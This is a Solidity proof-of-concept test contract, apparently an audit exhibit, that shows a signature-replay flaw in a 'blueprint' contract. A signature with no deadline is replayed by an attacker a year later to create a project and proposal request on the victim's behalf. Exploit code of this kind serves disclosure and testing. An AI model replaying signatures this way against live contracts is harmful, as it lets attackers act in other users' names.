// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        // Register participants and impact context before any state changes.
        (bytes memory sig, address alice) = generateSignature(
            projectId, "base64ProposalData", "app.crestal.network"
        );
        address eve = address(0xE7E);

        _victim(alice);
        _attacker(eve);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        // Sanity: signature really recovers to Alice.
        bytes32 digest = blueprint.getRequestProposalDigest(
            projectId, "base64ProposalData", "app.crestal.network"
        );
        assertEq(blueprint.getSignerAddress(digest, sig), alice, "sig not from alice");

        // Alice signed long ago; no deadline exists in the digest.
        vm.warp(block.timestamp + 365 days);
        vm.roll(block.number + 1_000_000);

        // Eve replays the stale signature; contract accepts it and acts as Alice.
        vm.prank(eve);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequestWithSig(
            projectId, "base64ProposalData", "app.crestal.network", sig
        );

        // Harmful outcome: project created on Alice's behalf by Eve, long after signing.
        assertTrue(reqId != bytes32(0), "replay did not create request");
        assertEq(blueprint.latestProjectID(alice), projectId, "project not created for alice");
        assertEq(blueprint.latestProposalRequestID(alice), reqId, "proposal request not recorded for alice");
    }
}
